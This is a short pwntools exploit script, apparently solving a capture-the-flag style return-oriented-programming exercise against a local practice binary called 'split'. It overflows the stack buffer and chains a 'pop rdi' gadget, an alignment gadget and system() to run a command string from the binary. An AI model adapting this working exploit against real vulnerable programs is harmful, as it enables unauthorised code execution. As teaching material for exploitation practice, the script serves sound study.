from pwn import *

# helps us to chain gadgets
rop = ROP("./split")
# define and starts the process, necessary to interact with the binary
p = process("./split") 


pop_rdi = p64(0x4007c3) # address of pop_rdi gadget
system = p64(0x400560)  # address of system() gadget
bincat = p64(0x601060)  # address of the string
ret_gadget = p64(rop.find_gadget(['ret'])[0]) # ALIGNEMENT !!!!!!

 # first send 40 bytes garbage, then pop the string value from the stack and mov it into rdi, dann call system() with the argument stored in rdi.
payload = b"A" * 40 + pop_rdi + bincat + ret_gadget + system

p.recvuntil(b"> ")  # when to start reading input
p.send(payload)     # send payload without newline
p.interactive() 
